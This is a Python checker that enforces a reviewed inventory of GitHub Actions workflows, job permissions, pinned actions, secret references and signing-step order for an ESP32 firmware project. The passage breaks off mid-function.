#!/usr/bin/env python3
"""Offline GitHub Actions trust-boundary and DAG contract with mutation canaries.

This checker deliberately validates Actions semantics rather than pretending its narrow workflow
scanner is a YAML parser. Its structured model comes from the same offline Psych AST parser. scripts/check-yaml-syntax.rb uses Ruby Psych for the real offline YAML
parse first; both are wired by scripts/repo-lint.sh and neither downloads actionlint or packages.
"""

from __future__ import annotations

import argparse
from collections import Counter
import hashlib
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile


ACTION = re.compile(r"^\s+(?:-\s+)?uses:\s*([^\s#]+)", re.MULTILINE)
PINNED_ACTION = re.compile(r"^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+@[0-9a-f]{40}$")
JOB = re.compile(r"^  ([A-Za-z0-9_-]+):\s*$", re.MULTILINE)
UNPRIVILEGED_PERMISSIONS = {
    ("build.yml", "prepare"): {"contents": "read", "pages": "read"},
    ("build.yml", "logic-test"): {"contents": "read"},
    ("build.yml", "logic-harness"): {"contents": "read"},
    ("build.yml", "build-target"): {"contents": "read"},
    ("build.yml", "build"): {"contents": "read"},
    ("build.yml", "independent-rebuild-target"): {"contents": "read"},
    ("build.yml", "independent-rebuild"): {"contents": "read"},
    ("signed-pr-preview.yml", "validate"): {
        "actions": "read",
        "contents": "read",
        "pull-requests": "read",
    },
    ("signed-pr-preview.yml", "trusted-host"): {"contents": "read"},
    ("signed-pr-preview.yml", "preview-version"): {"contents": "read"},
    ("signed-pr-preview.yml", "trusted-rebuild-target"): {"contents": "read"},
    ("signed-pr-preview.yml", "trusted-rebuild"): {"contents": "read"},
    ("bench-acceptance.yml", "ingest-report"): {"contents": "read"},
}

EXPECTED_WORKFLOW_JOBS = {
    "bench-acceptance.yml": {"ingest-report"},
    "build.yml": {
        "prepare", "logic-test", "logic-harness", "build-target", "build",
        "independent-rebuild-target", "independent-rebuild", "publish", "deploy",
    },
    "mirror-idf-image.yml": {"mirror"},
    "pr-policy.yml": {"current-head-records"},
    "pr-preview-cleanup.yml": {"cleanup-event", "discover-stale", "reconcile-stale"},
    "renovate.yaml": {"renovate"},
    "signed-pr-preview.yml": {"validate", "preview-version", "trusted-rebuild-target", "trusted-rebuild", "trusted-host", "sign-preview"},
}

EXPECTED_TOP_LEVEL_PERMISSIONS = {
    "bench-acceptance.yml": {"contents": "read"},
    "build.yml": {"contents": "read"},
    "mirror-idf-image.yml": {"contents": "read"},
    "pr-policy.yml": {"contents": "read", "pull-requests": "read"},
    "pr-preview-cleanup.yml": {"contents": "read", "pull-requests": "read"},
    "renovate.yaml": {"contents": "read", "pull-requests": "write"},
    "signed-pr-preview.yml": {"contents": "read"},
}

EXPECTED_JOB_PERMISSIONS = {
    ("bench-acceptance.yml", "ingest-report"): {"contents": "read"},
    ("build.yml", "prepare"): {"contents": "read", "pages": "read"},
    ("build.yml", "logic-test"): {"contents": "read"},
    ("build.yml", "logic-harness"): {"contents": "read"},
    ("build.yml", "build-target"): {"contents": "read"},
    ("build.yml", "build"): {"contents": "read"},
    ("build.yml", "independent-rebuild-target"): {"contents": "read"},
    ("build.yml", "independent-rebuild"): {"contents": "read"},
    ("build.yml", "publish"): {"actions": "read", "contents": "write", "pages": "read"},
    ("build.yml", "deploy"): {
        "actions": "read", "contents": "write", "pages": "write",
    },
    ("mirror-idf-image.yml", "mirror"): {"contents": "read", "packages": "write"},
    ("pr-policy.yml", "current-head-records"): {
        "contents": "read", "pull-requests": "read",
    },
    ("pr-preview-cleanup.yml", "cleanup-event"): {
        "contents": "write", "pages": "write", "pull-requests": "read",
    },
    ("pr-preview-cleanup.yml", "discover-stale"): {
        "contents": "read", "pull-requests": "read",
    },
    ("pr-preview-cleanup.yml", "reconcile-stale"): {
        "contents": "write", "pages": "write", "pull-requests": "read",
    },
    ("renovate.yaml", "renovate"): {"contents": "read", "pull-requests": "write"},
    ("signed-pr-preview.yml", "validate"): {
        "actions": "read", "contents": "read", "pull-requests": "read",
    },
    ("signed-pr-preview.yml", "trusted-host"): {"contents": "read"},
    ("signed-pr-preview.yml", "preview-version"): {"contents": "read"},
    ("signed-pr-preview.yml", "trusted-rebuild-target"): {"contents": "read"},
    ("signed-pr-preview.yml", "trusted-rebuild"): {"contents": "read"},
    ("signed-pr-preview.yml", "sign-preview"): {
        "actions": "read", "contents": "write", "pages": "write",
        "pull-requests": "read",
    },
}

EXPECTED_ACTIONS = {
    ("bench-acceptance.yml", "ingest-report"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("build.yml", "prepare"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("build.yml", "logic-test"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("build.yml", "logic-harness"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("build.yml", "build-target"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("build.yml", "build"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("build.yml", "independent-rebuild-target"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("build.yml", "independent-rebuild"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("build.yml", "publish"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
        "softprops/action-gh-release@efb35369e0ad2afab669f228072c1b0d510eae64",
    ),
    ("build.yml", "deploy"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
    ),
    ("mirror-idf-image.yml", "mirror"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("pr-policy.yml", "current-head-records"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("pr-preview-cleanup.yml", "cleanup-event"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("pr-preview-cleanup.yml", "discover-stale"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("pr-preview-cleanup.yml", "reconcile-stale"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    # Note: ("renovate.yaml", "renovate") is dynamic: validated in validate() against PINNED_ACTION.
    ("signed-pr-preview.yml", "validate"): (),
    ("signed-pr-preview.yml", "trusted-host"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("signed-pr-preview.yml", "preview-version"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
    ),
    ("signed-pr-preview.yml", "trusted-rebuild-target"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("signed-pr-preview.yml", "trusted-rebuild"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
    ("signed-pr-preview.yml", "sign-preview"): (
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c",
        "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
    ),
}

EXPECTED_SECRET_REFERENCES = {
    ("build.yml", "publish"): Counter({"OTA_SIGNING_KEY": 1}),
    ("build.yml", "deploy"): Counter({"GITHUB_TOKEN": 3}),
    ("pr-preview-cleanup.yml", "cleanup-event"): Counter({"GITHUB_TOKEN": 2}),
    ("pr-preview-cleanup.yml", "discover-stale"): Counter({"GITHUB_TOKEN": 1}),
    ("pr-preview-cleanup.yml", "reconcile-stale"): Counter({"GITHUB_TOKEN": 2}),
    ("renovate.yaml", "renovate"): Counter({"RENOVATE_TOKEN": 1}),
    ("signed-pr-preview.yml", "sign-preview"): Counter(
        {"OTA_SIGNING_KEY": 1, "GITHUB_TOKEN": 1}
    ),
}

SIGNING_ENVIRONMENT_JOBS = {
    ("build.yml", "publish"),
    ("signed-pr-preview.yml", "sign-preview"),
}

# Signing, publication, preview eligibility and cleanup bodies are reviewed as complete units.
# Scalar/step semantics below remain explanatory; exact bodies also close narrow-scanner gaps.
EXPECTED_PRIVILEGED_JOB_SHA256 = {
    ('build.yml', 'publish'): "84b30cc48ceb4e72d31dfad96b8ea2413f13a96c68546bbea3c288af342a6526",
    ('build.yml', 'deploy'): "c6400a38c054e4c28a3694df6cbf3bdc5411c20691d4dfa93b3d9308f29b6370",
    ('signed-pr-preview.yml', 'sign-preview'): "2222beed0b8590b49bf7299032e20ce763342a31846e7824b93bef07b191d761",
    ('signed-pr-preview.yml', 'validate'): "adf2cdb72c38f71415d7e1b71b43f4af0806d706589a09805eab13d0da021cb6",
    ('pr-preview-cleanup.yml', 'cleanup-event'): "c36a5602067c24346a24d2c431e4bec2860de35cc0101ee0d11113b30367890b",
    ('pr-preview-cleanup.yml', 'discover-stale'): "8669d8d2c7f0d295d9291e4b54dd19126ed549e9b82862d4747972bf64ab2b7e",
    ('pr-preview-cleanup.yml', 'reconcile-stale'): "9869eb7b4c3405527941a3c6120e1792701bffc571564ed4fc2092d54064d91d",
    ('mirror-idf-image.yml', 'mirror'): "d34257c18c0ac40f39c06583e2b56773179a097eb6b3e1821f02534b0bdcbe78",
}
# Canonical JSON of the scalar-preserving `on` subtree. Changing event types, dispatch inputs or
# schedules requires reviewing and updating this inventory; comments do not affect these digests.
EXPECTED_TRIGGER_SHA256 = {
    "bench-acceptance.yml": "68e21c743fa66c3f097aeb4e5b5c0df9cee49df0dc1977c52eadaca77595a00e",
    "build.yml": "0f085b92b085011b04de27225740efb938d10400a9e5f2a0b436a451cde1a59f",
    "mirror-idf-image.yml": "89acdff4b1574f424c3dd8449fe46f729c48cfc63986625fcd068e46ca5ab1ce",
    "pr-policy.yml": "96df64da9e79c5202cd8ca4113d400f3a79e1789691b33972709a6eed455ff85",
    "pr-preview-cleanup.yml": "a9b49e11119a21964df1ff72c05fc732af13b5f1ad81eb1b1bb821281f29efad",
    "renovate.yaml": "9ec819f2f3c2857af4713e29129f1f6bd35f563d6b746f77165766857aa1e944",
    "signed-pr-preview.yml": "d59c7040b41032896c1dfcdc96a10f1248e8fae579607c0e2b52da06c59fa60d",
}
EXPECTED_BUILD_MATRICES = {'build-target': {'target': ['esp32', 'esp32s3', 'esp32c3', 'esp32c6'], 'leg': '${{ fromJSON(github.ref == \'refs/heads/main\' && \'["primary"]\' || \'["primary","reproduction"]\') }}'}, 'independent-rebuild-target': {'target': ['esp32', 'esp32s3', 'esp32c3', 'esp32c6']}}
YAML_MODELS = {}
NON_PR = "github.event_name != 'pull_request'"
PUBLICATION_HOST_IF = NON_PR + " && needs.prepare.outputs.firmware == 'yes'"
PREVIEW_OR_NON_PR = (NON_PR + " || (github.event.pull_request.head.repo.full_name == github.repository "
                     "&& contains(github.event.pull_request.labels.*.name, 'signed-preview'))")
BUILD_JOIN_IF = "${{ always() && (" + NON_PR + " || needs.prepare.result != 'skipped') }}"
PUBLICATION_NEEDS = ["logic-test", "logic-harness", "build", "independent-rebuild"]
# Reviewed verdict on every dependency of the producer artifact join.
BUILD_NEEDS_GATE = (
    "        env:\n"
    "          NEEDS_PREPARE: ${{ needs.prepare.result }}\n"
    "          NEEDS_BUILD_TARGET: ${{ needs.build-target.result }}\n"
    "        run: |\n"
    "          set -euo pipefail\n"
    "          failed=0\n"
    '          for pair in "prepare=$NEEDS_PREPARE" "build-target=$NEEDS_BUILD_TARGET"; do\n'
    '            if [ "${pair#*=}" != success ]; then\n'
    "              echo \"::error::needed job ${pair%%=*} ended '${pair#*=}', not success\"\n"
    "              failed=1\n"
    "            fi\n"
    "          done\n"
    '          [ "$failed" -eq 0 ]\n'
)

TRUSTED_DEFAULT_ENV = "TRUSTED_DEFAULT_SHA: ${{ github.sha }}"
TRUSTED_DEFAULT_FETCH = "git fetch --no-tags origin"
TRUSTED_DEFAULT_COMPARE = 'if [ "$current_default" != "$TRUSTED_DEFAULT_SHA" ]; then'
SIGNED_ROOT_TEMPLATES = (
    "tesla-key-esp32.bin",
    "tesla-key-esp32-s3.bin",
    "tesla-key-esp32-c3.bin",
    "tesla-key-esp32-c6.bin",
    "tesla-key-esp32-{version}.bin",
    "tesla-key-esp32-s3-{version}.bin",
    "tesla-key-esp32-c3-{version}.bin",
    "tesla-key-esp32-c6-{version}.bin",
    "tesla-key-esp32-{version}-merged.bin",
    "tesla-key-esp32-s3-{version}-merged.bin",
    "tesla-key-esp32-c3-{version}-merged.bin",
    "tesla-key-esp32-c6-{version}-merged.bin",
)
SIGNED_STAGE_PATHS = tuple(
    f"_fw/{target}/{name}"
    for target in ("esp32", "esp32s3", "esp32c3", "esp32c6")
    for name in (
        "bootloader.bin", "partition-table.bin", "tesla-key-esp32.bin",
        "ota_data_initial.bin",
    )
)


class PolicyError(RuntimeError):
    pass


def require(condition: bool, message: str) -> None:
    if not condition:
        raise PolicyError(message)


def workflow_files(root: Path) -> list[Path]:
    directory = root / ".github/workflows"
    return sorted([*directory.glob("*.yml"), *directory.glob("*.yaml")])


def split_jobs(text: str, filename: str) -> tuple[str, dict[str, str]]:
    marker = re.search(r"^jobs:\s*$", text, re.MULTILINE)
    require(marker is not None, f"{filename}: top-level jobs map is missing")
    prefix = text[: marker.start()]
    body = text[marker.end():]
    matches = list(JOB.finditer(body))
    require(matches, f"{filename}: no jobs found")
    jobs: dict[str, str] = {}
    for index, match in enumerate(matches):
        end = matches[index + 1].start() if index + 1 < len(matches) else len(body)
        jobs[match.group(1)] = body[match.end():end]
    return prefix, jobs


def job_has_need(job: str, dependency: str) -> bool:
    single = re.search(r"^    needs:\s*([^\n#]+)", job, re.MULTILINE)
    if not single:
        return False
    value = single.group(1).strip()
    if value.startswith("[") and value.endswith("]"):
        return dependency in {part.strip() for part in value[1:-1].split(",")}
    return value == dependency


def job_permissions(job: str, label: str) -> dict[str, str]:
    marker = re.search(r"^    permissions:\s*$", job, re.MULTILINE)
    require(marker is not None, f"{label}: job-level permissions are missing")
    values: dict[str, str] = {}
    for line in job[marker.end():].splitlines():
        if line and not line.startswith("      "):
            break
        match = re.fullmatch(r"      ([a-z][a-z-]*):\s*(read|write|none)\s*", line)
        if match is None:
            continue
        require(match.group(1) not in values, f"{label}: duplicate permission {match.group(1)}")
        values[match.group(1)] = match.group(2)
    require(values, f"{label}: job-level permissions map is empty")
    return values


def top_level_permissions(prefix: str, label: str) -> dict[str, str]:
    marker = re.search(r"^permissions:\s*$", prefix, re.MULTILINE)
    require(marker is not None, f"{label}: top-level permissions must be explicit")
    values: dict[str, str] = {}
    for line in prefix[marker.end():].splitlines():
        if line and not line.startswith("  "):
            break
        match = re.fullmatch(r"  ([a-z][a-z-]*):\s*(read|write|none)\s*", line)
        if match is None:
            continue
        require(match.group(1) not in values,
                f"{label}: duplicate top-level permission {match.group(1)}")
        values[match.group(1)] = match.group(2)
    require(values, f"{label}: top-level permissions map is empty")
    return values


def validate_unprivileged_job(filename: str, name: str, job: str) -> None:
    label = f"{filename}:{name}"
    expected = UNPRIVILEGED_PERMISSIONS[(filename, name)]
    require(job_permissions(job, label) == expected,
            f"{label}: unprivileged permissions must be exact and read-only: {expected}")
    require(re.search(r"^    environment:\s*", job, re.MULTILINE) is None,
            f"{label}: unprivileged job must not declare an Environment")
    require("secrets." not in job and "OTA_SIGNING_KEY" not in job,
            f"{label}: unprivileged job must not reference secrets or the OTA key")
    require("id-token" not in job and not any(value == "write" for value in expected.values()),
            f"{label}: unprivileged job must not receive write or id-token scope")


def literal_run_blocks(job: str) -> tuple[str, ...]:
    blocks: list[str] = []
    pattern = re.compile(r"^        run: \|\n((?:^          .*\n)+)", re.MULTILINE)
    for match in pattern.finditer(job):
        blocks.append("\n".join(line[10:] for line in match.group(1).splitlines()))
    return tuple(blocks)


def signed_root_upload_paths(job: str) -> Counter[str]:
    return Counter(
        re.findall(r"^            (tesla-key-esp32[^\n]*\.bin)\s*$", job, re.MULTILINE)
    )


def signed_stage_upload_paths(job: str) -> Counter[str]:
    return Counter(re.findall(r"^            (_fw/[^\n]+)\s*$", job, re.MULTILINE))


def workflow_model(path: Path, text: str) -> dict:
    digest = hashlib.sha256(text.encode()).hexdigest()
    if digest not in YAML_MODELS:
        try:
            result = subprocess.run(
                ["ruby", str(Path(__file__).with_name("check-yaml-syntax.rb")), "--json", str(path)],
                capture_output=True, text=True, timeout=10, check=False,
            )
        except (OSError, subprocess.TimeoutExpired) as exc:
            raise PolicyError(f"{path.name}: offline YAML model unavailable: {exc}") from exc
        require(result.returncode == 0, f"{path.name}: YAML model rejected: {result.stderr.strip()}")
        try:
            model = json.loads(result.stdout)
        except ValueError as exc:
            raise PolicyError(f"{path.name}: invalid offline YAML model") from exc
        require(isinstance(model, dict), f"{path.name}: workflow must be a mapping")
        YAML_MODELS[digest] = model
    return YAML_MODELS[digest]


def validate_deploy_signed_candidate(steps: list[dict]) -> None:
    """Require the actual key-free deploy consumer, including all four signature checks."""
    name = "Validate downloaded signed root and local Pages bytes"
    expected = {
        "name": name,
        "env": {"DISPLAY_VERSION": "${{ needs.build.outputs.display-version }}",
                "SOURCE_SHA": "${{ github.sha }}"},
        "run": '''set -euo pipefail
python3 scripts/check-signed-root-inventory.py ./_deploy-input \\
  --version "$DISPLAY_VERSION"
python3 scripts/check-pages-manifest.py ./_deploy-input/_site \\
  --source-sha "$SOURCE_SHA" --version "$DISPLAY_VERSION"
python3 scripts/check-release-pages-bytes.py \\
  ./_deploy-input/_site ./_deploy-input --version "$DISPLAY_VERSION"
for row in 'esp32|' 'esp32s3|-s3' 'esp32c3|-c3' 'esp32c6|-c6'; do
  target="${row%%|*}"
  suffix="${row#*|}"
  python3 scripts/check-firmware-artifacts.py \\
    --target "$target" --version "$DISPLAY_VERSION" --signed-app \\
    --bootloader "_deploy-input/_fw/$target/bootloader.bin" \\
    --app "_deploy-input/tesla-key-esp32$suffix.bin" \\
    --expected-public-key-digest scripts/ota-signing-public-key.sha256
done
''',
    }
    matches = [(i, step) for i, step in enumerate(steps) if step.get("name") == name]
    require(len(matches) == 1 and matches[0][1] == expected,
            "build.yml:deploy must run the mandatory four-target production-pin consumer")
    names = [step.get("name") for step in steps]
    require(names.count("Download exact signed Release and Pages candidate") == 1
            and names.count("Deploy root site to gh-pages") == 1
            and names.count("Deploy dev site to gh-pages") == 1
            and names.index("Download exact signed Release and Pages candidate") < matches[0][0]
            < min(names.index("Deploy root site to gh-pages"), names.index("Deploy dev site to gh-pages")),
            "build.yml:deploy production-pin consumer must precede both branch writes")


def validate_signing_image_prefetch(steps: list[dict]) -> None:
    """The asynchronous operation may warm one pinned image, never cross the key boundary."""
    names = [step.get("name") for step in steps]
    start_name = "Start pinned Dev signing image pull"
    wait_name = "Require pinned Dev signing image before key provisioning"
    require(names.count(start_name) == names.count(wait_name) == 1,
            "Dev signing image prefetch must have one start and one required wait")
    start, wait = steps[names.index(start_name)], steps[names.index(wait_name)]
    command = 'bash scripts/prefetch-idf-image.sh {} "$RUNNER_TEMP/dev-signing-image"'
    require(start == {"name": start_name, "if": "needs.build.outputs.mode == 'dev'",
                      "run": command.format("start")},
            "Dev signing image prefetch start must be exact, key-free and Dev-only")
    require(wait == {"name": wait_name, "if": "steps.release-mode.outputs.mode == 'dev'",
                     "env": {"DISPLAY_VERSION": "${{ needs.build.outputs.display-version }}",
                             "SOURCE_SHA": "${{ github.sha }}"},
                     "run": command.format("wait") + '\n'
                            './scripts/select-release-version.sh --require-release-candidate "$SOURCE_SHA" "$DISPLAY_VERSION"\n'},
            "Dev signing image prefetch wait must fail closed and refresh source authority")
    order = ["Bind publish job to current main", start_name, "Download unsigned build",
             "Validate build provenance", "Classify first publication or immutable reuse",
             wait_name, "Provision OTA signing key", "Sign and stage release artifacts",
             "Remove OTA signing key"]
    require(all(names.count(name) == 1 for name in order)
            and [names.index(name) for name in order] == sorted(names.index(name) for name in order),
            "Dev signing image prefetch must complete before key provisioning, after provenance")


def validate(root: Path) -> None:
    files = workflow_files(root)
    require(files, "no workflow files found")
    actual_files = {path.name for path in files}
    require(
        actual_files == set(EXPECTED_WORKFLOW_JOBS),
        "workflow file inventory drift: "
        f"missing={sorted(set(EXPECTED_WORKFLOW_JOBS) - actual_files)}, "
        f"unreviewed={sorted(actual_files - set(EXPECTED_WORKFLOW_JOBS))}",
    )
    contents: dict[str, str] = {}
    jobs_by_file: dict[str, dict[str, str]] = {}

    for path in files:
        text = path.read_text(encoding="utf-8")
        name = path.name
        contents[name] = text
        require("\t" not in text, f"{name}: tabs are forbidden in YAML")
        require(text.endswith("\n"), f"{name}: missing final newline")
        prefix, jobs = split_jobs(text, name)
        model = workflow_model(path, text)
        trigger_digest = hashlib.sha256(json.dumps(model.get("on"), sort_keys=True, separators=(",", ":")).encode()).hexdigest()
        require(trigger_digest == EXPECTED_TRIGGER_SHA256[name], f"{name}: reviewed trigger schema drift")
        structured_jobs = model.get("jobs")
        require(isinstance(structured_jobs, dict) and set(structured_jobs) == set(jobs),
                f"{name}: structured job inventory drift")

        jobs_by_file[name] = jobs
        require(
            set(jobs) == EXPECTED_WORKFLOW_JOBS[name],
            f"{name}: job inventory drift: "
            f"missing={sorted(EXPECTED_WORKFLOW_JOBS[name] - set(jobs))}, "
            f"unreviewed={sorted(set(jobs) - EXPECTED_WORKFLOW_JOBS[name])}",
        )
        require(
            top_level_permissions(prefix, name) == EXPECTED_TOP_LEVEL_PERMISSIONS[name],
            f"{name}: top-level permissions must be exact: "
            f"{EXPECTED_TOP_LEVEL_PERMISSIONS[name]}",
        )
        require(model.get("permissions") == EXPECTED_TOP_LEVEL_PERMISSIONS[name],
                f"{name}: top-level permissions must be exact: {EXPECTED_TOP_LEVEL_PERMISSIONS[name]}")
        require("write-all" not in text and "read-all" not in text,
                f"{name}: broad permissions shortcut is forbidden")
        for use in ACTION.findall(text):
            require(PINNED_ACTION.fullmatch(use) is not None,
                    f"{name}: action is not pinned to one lowercase 40-hex commit: {use}")
        for job_name, job in jobs.items():
            key = (name, job_name)
            structured_job = structured_jobs[job_name]
            require(isinstance(structured_job, dict), f"{name}:{job_name}: job must be a mapping")
            require(structured_job.get("runs-on") == "ubuntu-26.04", f"{name}:{job_name}: reviewed runner must be ubuntu-26.04")
            steps = structured_job.get("steps")
            require(isinstance(steps, list) and all(isinstance(step, dict) for step in steps),
                    f"{name}:{job_name}: steps must be mappings")
            for step in steps:
                # gh rejects --slurp with its own output formatter. External jq is supported.
                for line in str(step.get("run", "")).replace("\\\n", " ").splitlines():
                    if re.search(r"\bgh\s+api\b", line) and "--slurp" in line:
                        gh_part = line.split("|", 1)[0]
                        require(not re.search(r"--(?:jq|template)(?:[=\s]|$)|(?:^|\s)-[qt]", gh_part),
                                f"{name}:{job_name}: gh api --slurp cannot use --jq or --template")
            if key in {("build.yml", "logic-test"), ("build.yml", "logic-harness")}:
                require(structured_job.get("if") == PUBLICATION_HOST_IF
                        and structured_job.get("needs") == "prepare"
                        and "continue-on-error" not in structured_job,
                        f"{name}:{job_name}: host gate must follow publication relevance and reject job failure")
            if key == ("build.yml", "build"):
                require("continue-on-error" not in structured_job,
                        "build.yml:build must not be continue-on-error")
            if key == ("build.yml", "logic-test"):
                vendor_steps = [step for step in steps if step.get("run") == "./scripts/verify-vendored-stub.sh --source"]
                require(len(vendor_steps) == 1 and set(vendor_steps[0]) == {"name", "run"},
                        "build.yml:logic-test must run the unconditional checked vendored source gate")
            actual_actions = tuple(step["uses"] for step in steps if "uses" in step)
            for action in actual_actions:
                require(isinstance(action, str) and PINNED_ACTION.fullmatch(action) is not None,
                        f"{name}:{job_name}: action is not pinned to one lowercase 40-hex commit: {action}")
            require("espressif/esp-idf-ci-action" not in job,
                    f"{name}:{job_name}: must use direct GHCR docker run instead of espressif/esp-idf-ci-action")
            for step in steps:
                run_text = str(step.get("run", ""))
                if "docker run " in run_text:
                    toolchain_steps = [
                        s for s in steps
                        if s.get("id") == "toolchain"
                        and 'echo "image=$(./scripts/idf-version.sh --image)" >> "$GITHUB_OUTPUT"' in str(s.get("run", ""))
                    ]
                    require(len(toolchain_steps) == 1,
                            f"{name}:{job_name}: toolchain step must emit image output for docker run")
                    require(isinstance(step.get("env"), dict)
                            and step["env"].get("IDF_IMAGE") == "${{ steps.toolchain.outputs.image }}"
                            and "docker run --rm --init" in run_text
                            and '"$IDF_IMAGE"' in run_text
                            and "--privileged" not in run_text
                            and ".ccache" not in run_text,
                            f"{name}:{job_name}: ESP-IDF image must bind cleanly to toolchain output")
            if key in {("build.yml", "build-target"), ("build.yml", "independent-rebuild-target")}:
                strategy = structured_job.get("strategy")
                require(isinstance(strategy, dict) and strategy.get("matrix") == EXPECTED_BUILD_MATRICES[job_name],
                        f"{name}:{job_name}: exact four-target matrix drift")

            require(
                job_permissions(job, f"{name}:{job_name}") == EXPECTED_JOB_PERMISSIONS[key],
                f"{name}:{job_name}: permissions must match the exact reviewed inventory: "
                f"{EXPECTED_JOB_PERMISSIONS[key]}",
            )
            require(structured_job.get("permissions") == EXPECTED_JOB_PERMISSIONS[key],
                    f"{name}:{job_name}: permissions must match the exact reviewed inventory: {EXPECTED_JOB_PERMISSIONS[key]}")
            if key == ("renovate.yaml", "renovate"):
                actions = actual_actions
                require(
                    len(actions) == 1
                    and actions[0].startswith("renovatebot/github-action@")
                    and PINNED_ACTION.fullmatch(actions[0]) is not None,
                    f"{name}:{job_name}: action inventory drift",
                )
            else:
                require(
                    actual_actions == EXPECTED_ACTIONS[key],
                    f"{name}:{job_name}: action inventory drift",
                )
            actual_secrets = Counter(re.findall(r"\bsecrets\.([A-Za-z_][A-Za-z0-9_]*)", job))
            require(
                actual_secrets == EXPECTED_SECRET_REFERENCES.get(key, Counter()),
                f"{name}:{job_name}: secret reference inventory drift",
            )
            environments = re.findall(r"^    environment:\s*([^\n#]+?)\s*$", job, re.MULTILINE)
            expected_environment = key in SIGNING_ENVIRONMENT_JOBS
            require(
                environments == (["firmware-signing"] if expected_environment else []),
                f"{name}:{job_name}: protected Environment inventory drift",
            )
            require(re.search(r"^    runs-on:\s*[^\n]+", job, re.MULTILINE) is not None,
                    f"{name}:{job_name}: runs-on is missing")
            require(re.search(r"^    timeout-minutes:\s*[1-9][0-9]*\s*$", job, re.MULTILINE) is not None,
                    f"{name}:{job_name}: positive timeout-minutes is missing")

    for (filename, job_name), _permissions in UNPRIVILEGED_PERMISSIONS.items():
        jobs = jobs_by_file.get(filename)
        require(jobs is not None and job_name in jobs,
                f"{filename}:{job_name}: required unprivileged job is missing")
        validate_unprivileged_job(filename, job_name, jobs[job_name])

    build = jobs_by_file.get("build.yml")
    require(build is not None, "build.yml is missing")
    for name in (
        "prepare", "logic-test", "logic-harness", "build-target", "build",
        "independent-rebuild-target", "independent-rebuild", "publish", "deploy",
    ):
        require(name in build, f"build.yml:{name} job is missing")
    require(build["prepare"].count("./scripts/release-relevance.sh --changed-dev") == 1
            and build["prepare"].count("./scripts/release-relevance.sh --changed-pr") == 1
            and "firmware: ${{ steps.changes.outputs.firmware }}" in build["prepare"],
            "build.yml:prepare must make one cumulative fail-closed firmware decision")
    for name in ("build-target", "build", "independent-rebuild-target"):
        require("FIRMWARE_RELEVANT: ${{ needs.prepare.outputs.firmware }}" in build[name]
                and 'case "$FIRMWARE_RELEVANT" in yes|no) ;; *) exit 1 ;; esac' in build[name]
                and "./scripts/release-relevance.sh" not in build[name],
                f"build.yml:{name} must consume the prepared firmware decision")
    main_workflow = workflow_model(root / ".github/workflows/build.yml", contents["build.yml"])
    host_model = main_workflow["jobs"]
    require(main_workflow.get("concurrency") == {
        "group": "build-${{ github.ref }}",
        "cancel-in-progress": "${{ github.ref != 'refs/heads/main' }}",
    }, "build.yml: main publication must remain serialized without cancellation in progress")
    changes_steps = [
        step for step in host_model["prepare"]["steps"]
        if step.get("id") == "changes" or step.get("name") == "Detect firmware-relevant changes"
    ]
    require(len(changes_steps) == 1,
            "build.yml:prepare must have exactly one Detect firmware-relevant changes step")
    changes_step = changes_steps[0]
    changes_env = changes_step.get("env") or {}
    changes_run = str(changes_step.get("run", ""))
    require(
        isinstance(changes_env, dict)
        and changes_env.get("EVENT_NAME") == "${{ github.event_name }}"
